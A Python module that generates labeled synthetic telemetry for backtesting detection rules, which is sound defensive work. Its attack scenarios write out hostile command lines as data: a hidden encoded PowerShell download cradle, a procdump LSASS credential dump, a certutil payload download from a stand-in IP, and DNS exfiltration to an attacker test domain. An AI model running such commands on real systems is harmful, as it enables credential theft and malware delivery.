"""Deterministic synthetic telemetry with labeled attack scenarios.

The point is a demo you can reproduce and reason about, not realism for its own
sake: every malicious event carries a `scenario` and a MITRE `technique`, which
lets the backtester score rule recall against expected coverage.
"""

from __future__ import annotations

import random
import string
from datetime import UTC, datetime, timedelta
from typing import Any

from .schema import COLUMNS

BASE_TIME = datetime(2026, 1, 1, tzinfo=UTC)
WINDOW = timedelta(hours=24)

SCENARIO_TECHNIQUE: dict[str, str] = {
    "encoded_powershell": "T1059.001",
    "lsass_dump": "T1003.001",
    "certutil_download": "T1105",
    "dns_exfil": "T1048.001",
    "cloud_persistence": "T1098.001",
    "brute_force": "T1110",
}

BENIGN_HOSTS = (
    "WS-ALICE",
    "WS-BOB",
    "WS-CAROL",
    "WS-DAVE",
    "SRV-DC01",
    "SRV-WEB01",
    "LT-EVE",
)
BENIGN_USERS = ("alice", "bob", "carol", "dave", "eve", "svc_backup", "svc_web")
BENIGN_DST_IPS = ("93.184.216.34", "140.82.112.4", "151.101.1.69", "8.8.8.8", "52.94.236.248")
BENIGN_DOMAINS = (
    "www.google.com",
    "api.github.com",
    "login.microsoftonline.com",
    "cdn.jsdelivr.net",
    "mail.contoso.com",
    "docs.python.org",
    "registry.npmjs.org",
)


def _basename(path: str) -> str:
    return path.replace("/", "\\").split("\\")[-1]


def _event(rng: random.Random, ts: datetime, event_type: str, **overrides: Any) -> dict[str, Any]:
    event: dict[str, Any] = {column: "" for column in COLUMNS}
    event.update(
        ts=ts,
        event_type=event_type,
        host=rng.choice(BENIGN_HOSTS),
        user=rng.choice(BENIGN_USERS),
        event_code=0,
        dst_port=0,
        label=0,
    )
    event.update(overrides)
    if event["process_path"] and not event["process_name"]:
        event["process_name"] = _basename(event["process_path"])
    return event


# name, path, command line, weight
BENIGN_PROCESSES = (
    (
        "explorer.exe",
        r"C:\Windows\explorer.exe",
        r"C:\Windows\explorer.exe",
        15,
    ),
    (
        "chrome.exe",
        r"C:\Program Files\Google\Chrome\Application\chrome.exe",
        r'"C:\Program Files\Google\Chrome\Application\chrome.exe" --type=renderer',
        15,
    ),
    (
        "svchost.exe",
        r"C:\Windows\System32\svchost.exe",
        r"C:\Windows\System32\svchost.exe -k netsvcs",
        15,
    ),
    (
        "Code.exe",
        r"C:\Users\alice\AppData\Local\Programs\Microsoft VS Code\Code.exe",
        r'"C:\Users\alice\AppData\Local\Programs\Microsoft VS Code\Code.exe"',
        10,
    ),
    (
        "cmd.exe",
        r"C:\Windows\System32\cmd.exe",
        r'cmd.exe /c "ipconfig /all"',
        10,
    ),
    (
        "powershell.exe",
        r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        r'powershell.exe -NoProfile -Command "Get-ChildItem C:\Users"',
        1,
    ),
    ("notepad.exe", r"C:\Windows\System32\notepad.exe", r"notepad.exe", 5),
    (
        "Teams.exe",
        r"C:\Users\bob\AppData\Local\Microsoft\Teams\current\Teams.exe",
        r'"C:\Users\bob\AppData\Local\Microsoft\Teams\current\Teams.exe"',
        5,
    ),
)

BENIGN_PARENTS = (
    (r"C:\Windows\explorer.exe", "explorer.exe"),
    (r"C:\Windows\System32\services.exe", "services.exe"),
    (r"C:\Windows\System32\cmd.exe", "cmd.exe"),
)

BENIGN_CLOUD_ACTIONS = (
    ("DescribeInstances", "ec2"),
    ("ListBuckets", "s3"),
    ("GetObject", "s3"),
    ("DescribeSecurityGroups", "ec2"),
    ("ListUsers", "iam"),
)


def _benign_event(rng: random.Random, ts: datetime) -> dict[str, Any]:
    event_type = rng.choices(
        ("process_start", "network_conn", "dns_query", "auth", "cloud_api"),
        weights=(40, 25, 20, 10, 5),
    )[0]

    if event_type == "process_start":
        name, path, command_line, _ = rng.choices(
            BENIGN_PROCESSES, weights=[item[3] for item in BENIGN_PROCESSES]
        )[0]
        parent_path, parent_name = rng.choice(BENIGN_PARENTS)
        return _event(
            rng,
            ts,
            "process_start",
            process_name=name,
            process_path=path,
            command_line=command_line,
            parent_process_name=parent_name,
            parent_process_path=parent_path,
            event_code=4688,
        )

    if event_type == "network_conn":
        return _event(
            rng,
            ts,
            "network_conn",
            dst_ip=rng.choice(BENIGN_DST_IPS),
            dst_port=rng.choice((443, 443, 443, 80, 8080)),
            src_ip=f"10.0.{rng.randint(0, 20)}.{rng.randint(2, 250)}",
        )

    if event_type == "dns_query":
        return _event(
            rng,
            ts,
            "dns_query",
            dns_query=rng.choice(BENIGN_DOMAINS),
            dst_ip="8.8.8.8",
            dst_port=53,
        )

    if event_type == "auth":
        return _event(
            rng,
            ts,
            "auth",
            event_code=4624,
            auth_result="success",
            src_ip=f"10.0.{rng.randint(0, 20)}.{rng.randint(2, 250)}",
        )

    action, service = rng.choice(BENIGN_CLOUD_ACTIONS)
    return _event(
        rng,
        ts,
        "cloud_api",
        api_action=action,
        api_service=service,
        user=f"arn:aws:iam::123456789012:user/{rng.choice(BENIGN_USERS)}",
        src_ip=f"203.0.113.{rng.randint(2, 250)}",
    )


def _attack_events(rng: random.Random, base: datetime) -> list[dict[str, Any]]:
    events: list[dict[str, Any]] = []

    def attack_time() -> datetime:
        return base + timedelta(seconds=rng.randrange(int(WINDOW.total_seconds())))

    # T1059.001 — encoded PowerShell
    for _ in range(40):
        events.append(
            _event(
                rng,
                attack_time(),
                "process_start",
                host=rng.choice(("WS-ALICE", "WS-BOB", "LT-EVE")),
                user=rng.choice(("alice", "bob", "eve")),
                process_name="powershell.exe",
                process_path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                command_line=(
                    "powershell.exe -NoP -W Hidden -enc "
                    "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA"
                ),
                parent_process_name="cmd.exe",
                parent_process_path=r"C:\Windows\System32\cmd.exe",
                event_code=4688,
                label=1,
                scenario="encoded_powershell",
                technique=SCENARIO_TECHNIQUE["encoded_powershell"],
            )
        )

    # T1003.001 — LSASS dump with procdump
    for _ in range(25):
        events.append(
            _event(
                rng,
                attack_time(),
                "process_start",
                host=rng.choice(("WS-ALICE", "SRV-DC01")),
                user="alice",
                process_name="procdump.exe",
                process_path=r"C:\Tools\procdump.exe",
                command_line=r"procdump.exe -accepteula -ma lsass.exe C:\Windows\Temp\lsass.dmp",
                parent_process_name="cmd.exe",
                parent_process_path=r"C:\Windows\System32\cmd.exe",
                event_code=4688,
                label=1,
                scenario="lsass_dump",
                technique=SCENARIO_TECHNIQUE["lsass_dump"],
            )
        )

    # T1105 — certutil download
    for _ in range(25):
        events.append(
            _event(
                rng,
                attack_time(),
                "process_start",
                host=rng.choice(("WS-BOB", "SRV-WEB01")),
                user="bob",
                process_name="certutil.exe",
                process_path=r"C:\Windows\System32\certutil.exe",
                command_line=(
                    r"certutil.exe -urlcache -split -f http://203.0.113.10/payload.exe "
                    r"C:\Users\Public\payload.exe"
                ),
                parent_process_name="cmd.exe",
                parent_process_path=r"C:\Windows\System32\cmd.exe",
                event_code=4688,
                label=1,
                scenario="certutil_download",
                technique=SCENARIO_TECHNIQUE["certutil_download"],
            )
        )

    # T1048.001 — DNS exfiltration
    alphabet = string.ascii_lowercase + string.digits
    for _ in range(60):
        label = "".join(rng.choices(alphabet, k=32))
        events.append(
            _event(
                rng,
                attack_time(),
                "dns_query",
                host=rng.choice(("WS-ALICE", "WS-CAROL")),
                user=rng.choice(("alice", "carol")),
                dns_query=f"{label}.tunnel.attacker.test",
                dst_ip="8.8.8.8",
                dst_port=53,
                label=1,
                scenario="dns_exfil",
                technique=SCENARIO_TECHNIQUE["dns_exfil"],
            )
        )

    # T1098.001 — cloud persistence via a new access key
    for _ in range(30):
        events.append(
            _event(
                rng,
                attack_time(),
                "cloud_api",
                user="arn:aws:iam::123456789012:user/attacker",
                api_action="CreateAccessKey",
                api_service="iam",
                src_ip="198.51.100.23",
                label=1,
                scenario="cloud_persistence",
                technique=SCENARIO_TECHNIQUE["cloud_persistence"],
            )
        )

    # T1110 — brute force: 8 users x 10 failures inside a 5 minute bucket
    cluster_start = base + timedelta(hours=13, minutes=30)
    for index in range(8):
        victim = f"victim{index}"
        for _ in range(10):
            ts = cluster_start + timedelta(seconds=rng.randint(0, 240))
            events.append(
                _event(
                    rng,
                    ts,
                    "auth",
                    host=f"WS-{victim.upper()}",
                    user=victim,
                    event_code=4625,
                    auth_result="failure",
                    src_ip="198.51.100.77",
                    label=1,
                    scenario="brute_force",
                    technique=SCENARIO_TECHNIQUE["brute_force"],
                )
            )

    return events


def _benign_edge_cases(rng: random.Random, base: datetime) -> list[dict[str, Any]]:
    """Events that make the demo rules interesting without being malicious."""

    events: list[dict[str, Any]] = []

    # Benign PowerShell activity: broad rules will match these.
    for _ in range(24):
        ts = base + timedelta(seconds=rng.randrange(int(WINDOW.total_seconds())))
        events.append(
            _event(
                rng,
                ts,
                "process_start",
                process_name="powershell.exe",
                process_path=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                command_line=r'powershell.exe -NoProfile -Command "Get-ChildItem C:\Users"',
                parent_process_name="explorer.exe",
                parent_process_path=r"C:\Windows\explorer.exe",
                event_code=4688,
                label=0,
                scenario="benign_powershell",
            )
        )

    # Benign CreateAccessKey by automation: the cloud rule's filter should drop it.
    for hour in (2, 8, 14, 20):
        ts = base + timedelta(hours=hour, minutes=rng.randint(0, 59))
        events.append(
            _event(
                rng,
                ts,
                "cloud_api",
                user="arn:aws:iam::123456789012:user/automation",
                api_action="CreateAccessKey",
                api_service="iam",
                src_ip="203.0.113.50",
                label=0,
                scenario="benign_automation",
            )
        )

    # A few failed logins that must stay under the aggregation threshold.
    for index in range(8):
        ts = base + timedelta(hours=index * 3, minutes=rng.randint(0, 30))
        events.append(
            _event(
                rng,
                ts,
                "auth",
                host=f"WS-BENIGN{index}",
                user=f"benign{index}",
                event_code=4625,
                auth_result="failure",
                src_ip="10.0.5.10",
                label=0,
                scenario="benign_failed_login",
            )
        )

    return events


def generate_events(
    seed: int = 42,
    benign: int = 5000,
    base_time: datetime = BASE_TIME,
) -> list[dict[str, Any]]:
    """Generate deterministic telemetry with ground-truth labels."""

    rng = random.Random(seed)
    events: list[dict[str, Any]] = []

    for _ in range(benign):
        ts = base_time + timedelta(seconds=rng.randrange(int(WINDOW.total_seconds())))
        events.append(_benign_event(rng, ts))

    events.extend(_benign_edge_cases(rng, base_time))
    events.extend(_attack_events(rng, base_time))

    events.sort(key=lambda event: event["ts"])
    for index, event in enumerate(events, start=1):
        event["event_id"] = f"e{index:08d}"

    return events
